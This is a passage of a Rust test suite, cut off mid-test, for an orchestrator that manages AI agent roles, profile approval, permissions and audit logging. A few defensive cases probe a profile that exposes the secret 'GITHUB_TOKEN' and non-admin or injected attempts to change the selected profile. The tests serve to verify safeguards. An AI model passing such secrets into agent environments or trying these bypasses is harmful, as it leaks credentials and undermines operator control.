use orchestrator::service::{AuthContext, OrchestratorService};
use orchestrator::util::{dumps, random_hex, sha256_hex};
use serde_json::{json, Value};
use std::fs;
use std::path::PathBuf;

struct Fixture {
    service: OrchestratorService,
    tmp: PathBuf,
    admin: AuthContext,
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.tmp);
    }
}

impl Fixture {
    fn new() -> Self {
        let tmp = std::env::temp_dir().join(format!(
            "orch-phase-u4a-{}-{}",
            std::process::id(),
            random_hex(6)
        ));
        fs::create_dir_all(&tmp).unwrap();
        let db_path = tmp.join("orchestrator.db").to_string_lossy().to_string();
        let service = OrchestratorService::new(&db_path).unwrap();
        let admin_token = service.issue_admin_token().unwrap();
        let admin = service.authenticate(Some(&admin_token)).unwrap();
        Self {
            service,
            tmp,
            admin,
        }
    }

    fn register_project(&self, project_id: &str, extra: Value) -> Value {
        let repo = self.tmp.join(project_id);
        fs::create_dir_all(&repo).unwrap();
        let mut args = json!({
            "project_id": project_id,
            "repo_path": repo.to_string_lossy(),
            "ci_config": {"cmd": "true"},
            "smoke_test_cmd": "true",
            "required_approvals": 1
        });
        for (k, v) in extra.as_object().unwrap() {
            args[k] = v.clone();
        }
        self.service
            .call_tool(&self.admin, "register_project", &args)
            .expect("register_project")
    }

    fn token(&self, project_id: &str, worker_id: &str, agent_id: &str, role: &str) -> AuthContext {
        let token = self
            .service
            .issue_worker_token(project_id, worker_id, agent_id, role, "")
            .expect("issue token");
        self.service.authenticate(Some(&token)).expect("auth")
    }

    fn ticket(&self, project_id: &str, title: &str) -> Value {
        self.service
            .call_tool(
                &self.admin,
                "create_ticket",
                &json!({
                    "project_id": project_id,
                    "payload": {
                        "type": "feature",
                        "title": title,
                        "description": "desc",
                        "acceptance_criteria": ["works"],
                        "depends_on": [],
                        "status": "ready"
                    }
                }),
            )
            .expect("create_ticket")
    }

    fn register_and_approve_profile(
        &self,
        project_id: &str,
        profile_id: &str,
        version: i64,
        profile: Value,
        approve: bool,
    ) -> Value {
        self.service
            .call_tool(
                &self.admin,
                "register_profile",
                &json!({
                    "project_id": project_id,
                    "profile_id": profile_id,
                    "version": version,
                    "profile": profile
                }),
            )
            .expect("register_profile");
        if !approve {
            return self
                .service
                .call_tool(
                    &self.admin,
                    "get_profile",
                    &json!({"project_id": project_id, "profile_id": profile_id, "version": version}),
                )
                .unwrap();
        }
        self.service
            .call_tool(
                &self.admin,
                "approve_profile",
                &json!({"project_id": project_id, "profile_id": profile_id, "version": version}),
            )
            .expect("approve_profile")
    }

    fn select_profile(&self, project_id: &str, profile_id: &str, version: i64) -> Value {
        self.service
            .call_tool(
                &self.admin,
                "select_project_profile",
                &json!({"project_id": project_id, "profile_id": profile_id, "version": version}),
            )
            .expect("select_project_profile")
    }
}

fn pm_permissions() -> Value {
    json!([
        "list_projects",
        "create_ticket",
        "get_tickets",
        "update_ticket",
        "update_ticket_status",
        "read_chat",
        "post_chat",
        "list_prs",
        "get_pr_diff",
        "wait_for_ci",
        "list_approvals",
        "list_validations",
        "list_review_tasks",
        "list_merge_queue",
        "list_artifacts",
        "read_artifact",
        "log_private_note",
        "list_decisions",
        "select_model",
        "list_files",
        "read_file",
        "search_code"
    ])
}

#[test]
fn profile_schema_rejects_unapproved_surfaces_and_invalid_commands() {
    let f = Fixture::new();
    f.register_project("proj", json!({}));
    let base = json!({"display_name": "Valid"});
    for (label, profile) in [
        ("missing display_name", json!({})),
        (
            "unknown field",
            json!({"display_name": "X", "trust_me": true}),
        ),
        (
            "secret-like database env",
            json!({"display_name": "X", "database": {"env": ["GITHUB_TOKEN"]}}),
        ),
        (
            "invalid validation kind",
            json!({"display_name": "X", "validation": {"phases": [{"name": "p", "kind": "game", "cmd": "true"}]}}),
        ),
        (
            "unknown permission tool",
            json!({"display_name": "X", "permissions": {"pm": ["not_a_tool"]}}),
        ),
        (
            "invalid command shape",
            json!({"display_name": "X", "commands": {"ci": 42}}),
        ),
        (
            "worker permissions missing runtime baseline",
            json!({"display_name": "X", "permissions": {"worker": ["claim_ticket"]}}),
        ),
        (
            "worker permissions missing wait_for_ci",
            json!({
                "display_name": "X",
                "permissions": {
                    "worker": [
                        "list_projects", "claim_ticket", "get_tickets", "renew_lease",
                        "release_lease", "open_pr", "list_prs", "post_chat"
                    ]
                }
            }),
        ),
        (
            "empty worker permission list",
            json!({"display_name": "X", "permissions": {"worker": []}}),
        ),
        (
            "pm permissions missing baseline",
            json!({"display_name": "X", "permissions": {"pm": ["get_tickets"]}}),
        ),
        (
            "pm permissions missing runtime tools",
            json!({
                "display_name": "X",
                "permissions": {
                    "pm": [
                        "list_projects", "get_tickets", "list_prs", "list_approvals",
                        "list_validations", "list_review_tasks", "list_merge_queue",
                        "read_chat", "select_model", "post_chat"
                    ]
                }
            }),
        ),
        (
            "validator permissions missing baseline",
            json!({"display_name": "X", "permissions": {"validator": ["claim_validation"]}}),
        ),
        (
            "owner permissions missing baseline",
            json!({"display_name": "X", "permissions": {"owner": ["get_tickets"]}}),
        ),
        (
            "validation required without phases",
            json!({"display_name": "X", "validation": {"required": true, "phases": []}}),
        ),
    ] {
        let err = f
            .service
            .call_tool(
                &f.admin,
                "register_profile",
                &json!({
                    "project_id": "proj",
                    "profile_id": "bad",
                    "version": 1,
                    "profile": profile
                }),
            )
            .unwrap_err();
        assert_eq!(err.code, "validation_error", "{label}");
    }
    let ok = f
        .service
        .call_tool(
            &f.admin,
            "register_profile",
            &json!({
                "project_id": "proj",
                "profile_id": "ok",
                "version": 1,
                "profile": base
            }),
        )
        .unwrap();
    assert_eq!(ok["status"], "pending");

    // profile_id must follow the same pattern as the schema validator: a
    // single-character id is valid, while uppercase/underscore are rejected
    // as validation errors rather than database failures.
    let short = f
        .service
        .call_tool(
            &f.admin,
            "register_profile",
            &json!({
                "project_id": "proj",
                "profile_id": "a",
                "version": 1,
                "profile": base
            }),
        )
        .unwrap();
    assert_eq!(short["status"], "pending");
    for bad in ["abC", "a_b"] {
        let err = f
            .service
            .call_tool(
                &f.admin,
                "register_profile",
                &json!({
                    "project_id": "proj",
                    "profile_id": bad,
                    "version": 1,
                    "profile": base
                }),
            )
            .unwrap_err();
        assert_eq!(err.code, "validation_error", "profile_id {bad}");
    }
}

#[test]
fn core_default_works_with_empty_linux_repo_without_game_profile() {
    let f = Fixture::new();
    let project = f.register_project(
        "coreproj",
        json!({"ticket_ready_mode": "auto", "human_approval_required": false, "ci_config": {}}),
    );
    assert_eq!(project["profile_id"], "");
    assert_eq!(project["profile_version"], 0);
    let profile = &project["effective_profile"];
    assert_eq!(profile["profile_id"], "core");
    assert_eq!(profile["version"], 1);
    assert_eq!(profile["source"], "builtin");
    assert_eq!(profile["display_name"], "Core Linux");
    assert_eq!(profile["validation"]["required"], false);
    assert!(profile["validation"]["phases"]
        .as_array()
        .unwrap()
        .is_empty());
    assert!(profile["database"]["required"] == false);
    let worker_prompt = profile["prompts"]["worker"].as_str().unwrap();
    assert!(worker_prompt.contains("software project"));
    assert!(!worker_prompt.contains("Sample Project"));

    let worker = f.token("coreproj", "w-1", "agent-w", "worker");
    let ticket = f.ticket("coreproj", "core ticket");
    let claim = f
        .service
        .call_tool(
            &worker,
            "claim_ticket",
            &json!({"project_id": "coreproj", "ticket_id": ticket["ticket_id"]}),
        )
        .unwrap();
    assert_eq!(claim["effective_profile"]["profile_id"], "core");
    assert!(!claim["effective_profile"]["prompts"]["worker"]
        .as_str()
        .unwrap()
        .contains("Sample Project"));

    // Empty project validation_config remains effective when no profile is selected.
    let listed = f
        .service
        .call_tool(&f.admin, "list_projects", &json!({}))
        .unwrap();
    assert_eq!(listed[0]["effective_profile"]["source"], "builtin");
    let validator = f.token("coreproj", "val-1", "agent-val", "validator");
    let claimed = f
        .service
        .call_tool(
            &validator,
            "claim_validation",
            &json!({"project_id": "coreproj"}),
        )
        .unwrap();
    assert_eq!(claimed["claimed"], false);
    assert_eq!(claimed["effective_profile"]["profile_id"], "core");
    let reviewer = f.token("coreproj", "rev-1", "agent-rev", "reviewer");
    let no_review = f
        .service
        .call_tool(
            &reviewer,
            "claim_review",
            &json!({"project_id": "coreproj"}),
        )
        .unwrap();
    assert_eq!(no_review["claimed"], false);
    assert_eq!(no_review["effective_profile"]["profile_id"], "core");

    // A project with no game configuration can complete the core ticket flow
    // without any validation phases.
    let pr = f
        .service
        .call_tool(
            &worker,
            "open_pr",
            &json!({
                "project_id": "coreproj",
                "ticket_id": ticket["ticket_id"],
                "branch": "feat/core",
                "title": "Core change",
                "description": "d",
                "expected_attempt": claim["lease"]["attempt"],
                "expected_run_id": claim["run"]["run_id"]
            }),
        )
        .unwrap();
    assert_eq!(pr["status"], "open");
}

#[test]
fn profile_versions_require_operator_approval_and_are_immutable() {
    let f = Fixture::new();
    f.register_project("proj", json!({}));
    let worker = f.token("proj", "w-1", "agent-w", "worker");
    let pm = f.token("proj", "pm-1", "pm-agent", "pm");
    let profile = json!({
        "display_name": "Custom",
        "prompts": {"worker": "Custom worker prompt"},
        "commands": {"build": "make build", "ci": ["true"]},
        "database": {"required": true, "engine": "sqlite", "env": ["WORKER_DB_HOST"]},
        "validation": {
            "required": true,
            "phases": [{"name": "build", "kind": "build", "cmd": "true"}]
        },
        "permissions": {
            "pm": pm_permissions()
        }
    });

    for (ctx, tool, args) in [
        (
            &worker,
            "register_profile",
            json!({"project_id": "proj", "profile_id": "custom", "version": 1, "profile": profile.clone()}),
        ),
        (
            &worker,
            "approve_profile",
            json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        ),
        (
            &worker,
            "select_project_profile",
            json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        ),
        (&worker, "list_profiles", json!({"project_id": "proj"})),
        (
            &worker,
            "get_profile",
            json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        ),
    ] {
        let err = f.service.call_tool(ctx, tool, &args).unwrap_err();
        assert_eq!(err.code, "forbidden", "{tool} must be admin-only");
    }

    let pending = f.register_and_approve_profile("proj", "custom", 1, profile.clone(), false);
    assert_eq!(pending["status"], "pending");
    assert!(pending["approved_at"].is_null());
    assert_eq!(pending["content_hash"].as_str().unwrap().len(), 64);
    let listed = f
        .service
        .call_tool(
            &f.admin,
            "list_profiles",
            &json!({"project_id": "proj", "status": "pending"}),
        )
        .unwrap();
    assert_eq!(listed.as_array().unwrap().len(), 1);

    // Pending versions cannot be selected.
    let err = f
        .service
        .call_tool(
            &f.admin,
            "select_project_profile",
            &json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        )
        .unwrap_err();
    assert_eq!(err.code, "invalid_state");

    // Same version with different content is rejected; identical content is idempotent.
    let mut changed = profile.clone();
    changed["display_name"] = json!("Custom changed");
    let err = f
        .service
        .call_tool(
            &f.admin,
            "register_profile",
            &json!({
                "project_id": "proj", "profile_id": "custom", "version": 1, "profile": changed
            }),
        )
        .unwrap_err();
    assert_eq!(err.code, "conflict");
    let same = f
        .service
        .call_tool(
            &f.admin,
            "register_profile",
            &json!({
                "project_id": "proj", "profile_id": "custom", "version": 1, "profile": profile
            }),
        )
        .unwrap();
    assert_eq!(same["status"], "pending");

    let approved = f
        .service
        .call_tool(
            &f.admin,
            "approve_profile",
            &json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        )
        .unwrap();
    assert_eq!(approved["status"], "approved");
    assert_eq!(approved["approved_by"], "admin");
    assert!(approved["approved_at"].is_string());
    let again = f
        .service
        .call_tool(
            &f.admin,
            "approve_profile",
            &json!({"project_id": "proj", "profile_id": "custom", "version": 1}),
        )
        .unwrap();
    assert_eq!(again["status"], "approved");

    // A worker cannot alter the approved profile or selection through project updates.
    let err = f
        .service
        .call_tool(
            &pm,
            "update_project",
            &json!({"project_id": "proj", "profile_id": "evil"}),
        )
        .unwrap_err();
    assert_eq!(err.code, "forbidden");
    // Admin update_project schema cannot inject profile fields either.
    for body in [
        json!({"project_id": "proj", "profile_id": "evil"}),
        json!({"project_id": "proj", "profile_json": {"display_name": "evil"}}),
    ] {
        let err = f
            .service
            .call_tool(&f.admin, "update_project", &body)
            .unwrap_err();
        assert_eq!(err.code, "validation_error");
    }
}

#[test]
fn selected_approved_profile_supersedes_pr_and_project_config_and_restricts_permissions() {
    let f = Fixture::new();
    f.register_project(
        "proj",
        json!({
            "ticket_ready_mode": "auto",
            "human_approval_required": false,
            "validation_config": {
                "required": false,
                "phases": [{"name": "legacy", "kind": "build", "cmd": "true"}]
            }
        }),
    );
    let worker = f.token("proj", "w-1", "agent-w", "worker");
    let pm = f.token("proj", "pm-1", "pm-agent", "pm");
    let validator = f.token("proj", "val-1", "agent-val", "validator");

    let profile = json!({
        "display_name": "Restricted",
        "prompts": {
            "worker": "Restricted worker prompt",
            "reviewer": "Restricted reviewer prompt",
            "pm": "Restricted PM prompt"
        },
        "commands": {"build": "make build", "ci": ["true"]},
        "database": {"required": true, "engine": "mariadb", "env": ["WORKER_DB_HOST"]},
        "validation": {
            "required": true,
            "phases": [
                {"name": "build", "kind": "build", "cmd": "true"},
                {"name": "lua", "kind": "lua", "cmd": "true"},
                {"name": "server", "kind": "server", "cmd": "true"},
                {"name": "visual", "kind": "visual", "cmd": "true"},
                {"name": "smoke", "kind": "smoke", "cmd": "true"}
            ]
        },
        "permissions": {
            "pm": pm_permissions(),
            "worker": [
                "list_projects",
                "claim_ticket",
                "get_tickets",
                "renew_lease",
                "release_lease",
                "open_pr",
                "list_prs",
                "wait_for_ci",
                "post_chat"
            ],
            "reviewer": ["claim_review", "review_pr", "release_review"],
            "validator": ["claim_validation", "register_artifact", "record_validation"]
        }
    });
    f.register_and_approve_profile("proj", "restricted", 1, profile.clone(), true);
    let selected = f.select_profile("proj", "restricted", 1);
    assert_eq!(selected["profile_id"], "restricted");
    assert_eq!(selected["profile_version"], 1);
    let effective = &selected["effective_profile"];
    assert_eq!(effective["source"], "snapshot");
    assert_eq!(effective["prompts"]["worker"], "Restricted worker prompt");
    assert_eq!(effective["database"]["engine"], "mariadb");
    assert_eq!(
        effective["validation"]["phases"].as_array().unwrap().len(),
        5
    );
    assert_eq!(effective["content_hash"].as_str().unwrap().len(), 64);

    // A PR cannot change the selected profile: project updates are admin-only
    // and the snapshot remains authoritative even if project config changes.
    let updated = f
        .service
        .call_tool(
            &f.admin,
            "update_project",
            &json!({
                "project_id": "proj",
                "validation_config": {
                    "required": false,
                    "phases": [{"name": "changed", "kind": "build", "cmd": "true"}]
                }
            }),
        )
        .unwrap();
    assert_eq!(updated["profile_id"], "restricted");
    assert_eq!(
        updated["effective_profile"]["validation"]["phases"][0]["name"],
        "build"
    );

    let ticket = f.ticket("proj", "restricted ticket");
    let claim_args = json!({
        "project_id": "proj",
        "ticket_id": ticket["ticket_id"],
        "claim_key": "claim-replay-001"
    });
    let claim = f
        .service
        .call_tool(&worker, "claim_ticket", &claim_args)
        .unwrap();
    assert_eq!(claim["effective_profile"]["profile_id"], "restricted");
    assert_eq!(
        claim["effective_profile"]["prompts"]["worker"],
        "Restricted worker prompt"
    );
    // Replaying the same claim_key returns the same attempt along with the
    // selected effective_profile.
    let replay = f
        .service
        .call_tool(&worker, "claim_ticket", &claim_args)
        .unwrap();
    assert_eq!(replay["ticket"]["ticket_id"], claim["ticket"]["ticket_id"]);
    assert_eq!(replay["run"]["run_id"], claim["run"]["run_id"]);
    assert_eq!(replay["lease"]["ticket_id"], claim["lease"]["ticket_id"]);
    assert_eq!(replay["effective_profile"]["profile_id"], "restricted");
    assert_eq!(
        replay["effective_profile"]["prompts"]["worker"],
        "Restricted worker prompt"
    );

    let pr = f
        .service
        .call_tool(
            &worker,
            "open_pr",
            &json!({
                "project_id": "proj",
                "ticket_id": ticket["ticket_id"],
                "branch": "feat/restricted",
                "title": "PR",
                "description": "d",
                "expected_attempt": claim["lease"]["attempt"],
                "expected_run_id": claim["run"]["run_id"]
            }),
        )
        .unwrap();
    let pr_id = pr["pr_id"].as_str().unwrap();
    f.service
        .push_observed(&f.admin, "proj", pr_id, "sha1", "diff", false)
        .unwrap();
    // The worker runtime baseline includes wait_for_ci for the durable Bolt
    // CI wait path and must survive a profile permission list.
    let ci = f
        .service
        .call_tool(
            &worker,
            "wait_for_ci",
            &json!({"project_id": "proj", "pr_id": pr_id}),
        )
        .unwrap();
    assert_eq!(ci["status"], "pending");
    let reviewer = f.token("proj", "rev-1", "agent-rev", "reviewer");
    let review_claim = f
        .service
        .call_tool(&reviewer, "claim_review", &json!({"project_id": "proj"}))
        .unwrap();
    assert_eq!(review_claim["claimed"], true);
    assert_eq!(
        review_claim["effective_profile"]["prompts"]["reviewer"],
        "Restricted reviewer prompt"
    );
    f.service
        .call_tool(
            &f.admin,
            "request_validation",
            &json!({"project_id": "proj", "pr_id": pr_id}),
        )
        .unwrap();
    let claimed = f
        .service
        .call_tool(
            &validator,
            "claim_validation",
            &json!({"project_id": "proj"}),
        )
        .unwrap();
    assert_eq!(claimed["claimed"], true);
    let phases = claimed["validation_config"]["phases"].as_array().unwrap();
    assert_eq!(phases.len(), 5);
    let kinds: Vec<&str> = phases
        .iter()
        .map(|phase| phase["kind"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, vec!["build", "lua", "server", "visual", "smoke"]);
    assert_eq!(claimed["validation_config"]["required"], true);
    assert_eq!(claimed["effective_profile"]["profile_id"], "restricted");

    // Profile permissions restrict the non-admin role surface; absent roles keep defaults.
    let allowed = f
        .service
        .call_tool(&pm, "get_tickets", &json!({"project_id": "proj"}))
        .unwrap();
    assert_eq!(allowed.as_array().unwrap().len(), 1);
    let pm_projects = f
        .service
        .call_tool(&pm, "list_projects", &json!({}))
        .unwrap();
    assert_eq!(pm_projects.as_array().unwrap().len(), 1);
    // The PM runtime baseline includes the PM mutation and repository-read
    // tools, so a valid profile list must keep create_ticket available.
    let created = f
        .service
        .call_tool(
            &pm,
            "create_ticket",
            &json!({
                "project_id": "proj",
                "payload": {
                    "type": "feature", "title": "pm ticket", "description": "d",
                    "acceptance_criteria": ["x"], "depends_on": []
                }
            }),
        )
        .unwrap();
    assert!(created["ticket_id"].is_string());
    let artifacts = f
        .service
        .call_tool(&pm, "list_artifacts", &json!({"project_id": "proj"}))
        .unwrap();
    assert!(artifacts.as_array().is_some());
    // Role-exclusive tools keep the fatal `forbidden` classification even
    // when a restricted profile omits them; `profile_forbidden` is non-fatal
    // and reserved for tools the caller's role is allowed to use.
    for (ctx, tool, args) in [
        (&worker, "claim_validation", json!({"project_id": "proj"})),
        (
            &worker,
            "update_ticket",
            json!({"project_id": "proj", "ticket_id": "T-1", "changes": {"title": "x"}}),
        ),
        (
            &worker,
            "read_artifact",
            json!({"project_id": "proj", "artifact_id": "a-1"}),
        ),
        (&reviewer, "claim_ticket", json!({"project_id": "proj"})),
        (&validator, "claim_review", json!({"project_id": "proj"})),
        (
            &validator,
            "update_ticket",
            json!({"project_id": "proj", "ticket_id": "T-1", "changes": {"title": "x"}}),
        ),
    ] {
        let denied = f.service.call_tool(ctx, tool, &args).unwrap_err();
        assert_eq!(denied.code, "forbidden", "{tool} for {}", ctx.role);
    }
    // Admin-only tools must keep the fatal `forbidden` classification even
    // when a restricted profile omits them; `profile_forbidden` is non-fatal.
    for (tool, args) in [
        (
            "approve_profile",
            json!({"project_id": "proj", "profile_id": "restricted", "version": 1}),
        ),
        ("list_profiles", json!({"project_id": "proj"})),
    ] {
        let denied_admin = f.service.call_tool(&worker, tool, &args).unwrap_err();
        assert_eq!(denied_admin.code, "forbidden", "{tool}");
    }
    // Tools without project_id (list_projects) are checked against the
    // caller's own project profile; reviewer permissions omit it here.
    let reviewer_denied = f
        .service
        .call_tool(&reviewer, "list_projects", &json!({}))
        .unwrap_err();
    assert_eq!(reviewer_denied.code, "profile_forbidden");
    let admin_projects = f
        .service
        .call_tool(&f.admin, "list_projects", &json!({}))
        .unwrap();
    assert_eq!(admin_projects.as_array().unwrap().len(), 1);
}

#[test]
fn sample_profile_preset_matches_current_prompts_commands_and_validation() {
    let raw = fs::read_to_string(
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("profiles")
            .join("sample")
            .join("1.json"),
    )
    .expect("sample preset");
    let profile: Value = serde_json::from_str(&raw).expect("valid json");
    assert_eq!(profile["display_name"], "Sample Project");
    assert!(profile["prompts"]["worker"]
        .as_str()
        .unwrap()
        .contains("sample software project"));
    assert_eq!(profile["database"]["required"], true);
    assert_eq!(profile["database"]["engine"], "mariadb");
    let phases = profile["validation"]["phases"].as_array().unwrap();
    let kinds: Vec<&str> = phases
        .iter()
        .map(|phase| phase["kind"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, vec!["build", "lua", "server", "visual", "smoke"]);

    let f = Fixture::new();
    f.register_project(
        "sample",
        json!({"ticket_ready_mode": "auto", "human_approval_required": false}),
    );
    f.register_and_approve_profile("sample", "sample", 1, profile.clone(), true);
    let selected = f.select_profile("sample", "sample", 1);
    let effective = &selected["effective_profile"];
    assert_eq!(effective["profile_id"], "sample");
    assert_eq!(effective["version"], 1);
    assert_eq!(effective["prompts"]["worker"], profile["prompts"]["worker"]);
    assert_eq!(effective["commands"], profile["commands"]);
    assert_eq!(effective["database"], profile["database"]);
    assert_eq!(effective["validation"], profile["validation"]);

    let worker = f.token("sample", "w-1", "worker-1", "worker");
    let ticket = f.ticket("sample", "Sample ticket");
    let claim = f
        .service
        .call_tool(
            &worker,
            "claim_ticket",
            &json!({"project_id": "sample", "ticket_id": ticket["ticket_id"]}),
        )
        .unwrap();
    assert_eq!(claim["effective_profile"]["profile_id"], "sample");
    assert_eq!(
        claim["effective_profile"]["prompts"]["worker"],
        "You are an implementation worker for a sample software project."
    );
}

#[test]
fn core_profile_preset_matches_builtin_profile_and_validates() {
    let raw = fs::read_to_string(
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("profiles")
            .join("core")
            .join("1.json"),
    )
    .expect("core preset");
    let preset: Value = serde_json::from_str(&raw).expect("valid json");
    let builtin = orchestrator::service::builtin_core_profile();
    for field in [
        "display_name",
        "prompts",
        "commands",
        "database",
        "validation",
        "permissions",
    ] {
        assert_eq!(preset[field], builtin[field], "core preset field {field}");
    }

    let f = Fixture::new();
    f.register_project("core", json!({}));
    f.register_and_approve_profile("core", "core", 1, preset.clone(), true);
    let selected = f.select_profile("core", "core", 1);
    let effective = &selected["effective_profile"];
    assert_eq!(effective["content_hash"], builtin["content_hash"]);
    for field in [
        "display_name",
        "prompts",
        "commands",
        "database",
        "validation",
        "permissions",
    ] {
        assert_eq!(
            effective[field], preset[field],
            "selected core field {field}"
        );
    }
}

#[test]
fn profile_archive_retires_versions_and_rejects_selection_or_reapproval() {
    let f = Fixture::new();
    f.register_project("proj", json!({}));
    let worker = f.token("proj", "w-1", "agent-w", "worker");
    let profile = json!({"display_name": "Archivable"});

    f.register_and_approve_profile("proj", "arch", 1, profile.clone(), true);
    f.select_profile("proj", "arch", 1);
    let err = f
        .service
        .call_tool(
            &f.admin,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "arch", "version": 1}),
        )
        .unwrap_err();
    assert_eq!(err.code, "invalid_state");

    f.register_and_approve_profile("proj", "arch", 2, profile.clone(), true);
    f.select_profile("proj", "arch", 2);
    let archived = f
        .service
        .call_tool(
            &f.admin,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "arch", "version": 1}),
        )
        .unwrap();
    assert_eq!(archived["status"], "archived");
    let again = f
        .service
        .call_tool(
            &f.admin,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "arch", "version": 1}),
        )
        .unwrap();
    assert_eq!(again["status"], "archived");
    let listed = f
        .service
        .call_tool(
            &f.admin,
            "list_profiles",
            &json!({"project_id": "proj", "status": "archived"}),
        )
        .unwrap();
    assert_eq!(listed.as_array().unwrap().len(), 1);
    for (tool, args) in [
        (
            "approve_profile",
            json!({"project_id": "proj", "profile_id": "arch", "version": 1}),
        ),
        (
            "select_project_profile",
            json!({"project_id": "proj", "profile_id": "arch", "version": 1}),
        ),
        (
            "register_profile",
            json!({
                "project_id": "proj",
                "profile_id": "arch",
                "version": 1,
                "profile": profile
            }),
        ),
    ] {
        let err = f.service.call_tool(&f.admin, tool, &args).unwrap_err();
        let expected = if tool == "register_profile" {
            "conflict"
        } else {
            "invalid_state"
        };
        assert_eq!(err.code, expected, "{tool}");
    }
    let denied = f
        .service
        .call_tool(
            &worker,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "arch", "version": 2}),
        )
        .unwrap_err();
    assert_eq!(denied.code, "forbidden");
}

#[test]
fn request_validation_requires_phases_in_selected_profile() {
    let f = Fixture::new();
    f.register_project(
        "proj",
        json!({
            "ticket_ready_mode": "auto",
            "human_approval_required": false,
            "validation_config": {
                "required": false,
                "phases": [{"name": "legacy", "kind": "build", "cmd": "true"}]
            }
        }),
    );
    let profile = json!({
        "display_name": "No validation",
        "validation": {"required": false, "phases": []}
    });
    f.register_and_approve_profile("proj", "empty", 1, profile, true);
    f.select_profile("proj", "empty", 1);

    let worker = f.token("proj", "w-1", "agent-w", "worker");
    let ticket = f.ticket("proj", "ticket");
    let claim = f
        .service
        .call_tool(
            &worker,
            "claim_ticket",
            &json!({"project_id": "proj", "ticket_id": ticket["ticket_id"]}),
        )
        .unwrap();
    let pr = f
        .service
        .call_tool(
            &worker,
            "open_pr",
            &json!({
                "project_id": "proj",
                "ticket_id": ticket["ticket_id"],
                "branch": "feat/no-validation",
                "title": "PR",
                "description": "d",
                "expected_attempt": claim["lease"]["attempt"],
                "expected_run_id": claim["run"]["run_id"]
            }),
        )
        .unwrap();
    let pr_id = pr["pr_id"].as_str().unwrap();
    f.service
        .push_observed(&f.admin, "proj", pr_id, "sha1", "diff", false)
        .unwrap();
    let err = f
        .service
        .call_tool(
            &f.admin,
            "request_validation",
            &json!({"project_id": "proj", "pr_id": pr_id}),
        )
        .unwrap_err();
    assert_eq!(err.code, "validation_error");
    let listed = f
        .service
        .call_tool(&f.admin, "list_validations", &json!({"project_id": "proj"}))
        .unwrap();
    assert!(listed.as_array().unwrap().is_empty());
}

#[test]
fn claim_validation_rejects_pending_validation_when_selected_profile_has_no_phases() {
    let f = Fixture::new();
    f.register_project(
        "proj",
        json!({
            "ticket_ready_mode": "auto",
            "human_approval_required": false,
            "validation_config": {
                "required": false,
                "phases": [{"name": "legacy", "kind": "build", "cmd": "true"}]
            }
        }),
    );
    let worker = f.token("proj", "w-1", "agent-w", "worker");
    let validator = f.token("proj", "val-1", "agent-val", "validator");
    let ticket = f.ticket("proj", "pending validation");
    let claim = f
        .service
        .call_tool(
            &worker,
            "claim_ticket",
            &json!({"project_id": "proj", "ticket_id": ticket["ticket_id"]}),
        )
        .unwrap();
    let pr = f
        .service
        .call_tool(
            &worker,
            "open_pr",
            &json!({
                "project_id": "proj",
                "ticket_id": ticket["ticket_id"],
                "branch": "feat/pending-validation",
                "title": "PR",
                "description": "d",
                "expected_attempt": claim["lease"]["attempt"],
                "expected_run_id": claim["run"]["run_id"]
            }),
        )
        .unwrap();
    let pr_id = pr["pr_id"].as_str().unwrap();
    f.service
        .push_observed(&f.admin, "proj", pr_id, "sha1", "diff", false)
        .unwrap();
    f.service
        .call_tool(
            &f.admin,
            "request_validation",
            &json!({"project_id": "proj", "pr_id": pr_id}),
        )
        .unwrap();

    // Selecting an approved profile without phases after the validation was
    // requested must block dispatch instead of claiming the pending record.
    let profile = json!({
        "display_name": "No validation",
        "validation": {"required": false, "phases": []}
    });
    f.register_and_approve_profile("proj", "empty", 1, profile, true);
    f.select_profile("proj", "empty", 1);

    let err = f
        .service
        .call_tool(
            &validator,
            "claim_validation",
            &json!({"project_id": "proj"}),
        )
        .unwrap_err();
    assert_eq!(err.code, "validation_error");
    let listed = f
        .service
        .call_tool(&f.admin, "list_validations", &json!({"project_id": "proj"}))
        .unwrap();
    let validations = listed.as_array().unwrap();
    assert_eq!(validations.len(), 1);
    assert_eq!(validations[0]["status"], "pending");
    assert_eq!(validations[0]["claimed_by"], "");
}

#[test]
fn profile_operations_record_one_audit_event_per_transition() {
    let f = Fixture::new();
    f.register_project("proj", json!({}));
    let profile = json!({"display_name": "Audited"});
    f.register_and_approve_profile("proj", "aud", 1, profile.clone(), false);

    // Idempotent register does not duplicate the audit event.
    f.service
        .call_tool(
            &f.admin,
            "register_profile",
            &json!({
                "project_id": "proj",
                "profile_id": "aud",
                "version": 1,
                "profile": profile
            }),
        )
        .unwrap();
    f.service
        .call_tool(
            &f.admin,
            "approve_profile",
            &json!({"project_id": "proj", "profile_id": "aud", "version": 1}),
        )
        .unwrap();
    f.service
        .call_tool(
            &f.admin,
            "approve_profile",
            &json!({"project_id": "proj", "profile_id": "aud", "version": 1}),
        )
        .unwrap();
    f.select_profile("proj", "aud", 1);
    f.register_and_approve_profile("proj", "aud", 2, profile.clone(), true);
    f.select_profile("proj", "aud", 2);
    f.service
        .call_tool(
            &f.admin,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "aud", "version": 1}),
        )
        .unwrap();
    // Idempotent archive does not duplicate the audit event either.
    f.service
        .call_tool(
            &f.admin,
            "archive_profile",
            &json!({"project_id": "proj", "profile_id": "aud", "version": 1}),
        )
        .unwrap();

    let events = f.service.list_audit(&f.admin, Some("proj")).unwrap();
    let events = events.as_array().unwrap();
    let count = |action: &str| {
        events
            .iter()
            .filter(|event| event["action"] == json!(action))
            .count()
    };
    assert_eq!(count("register_profile"), 2);
    assert_eq!(count("approve_profile"), 2);
    assert_eq!(count("select_project_profile"), 2);
    assert_eq!(count("archive_profile"), 1);
    for event in events.iter().filter(|event| {
        matches!(
            event["action"].as_str(),
            Some("register_profile" | "approve_profile" | "archive_profile")
        )
    }) {
        assert_eq!(event["actor"], "admin");
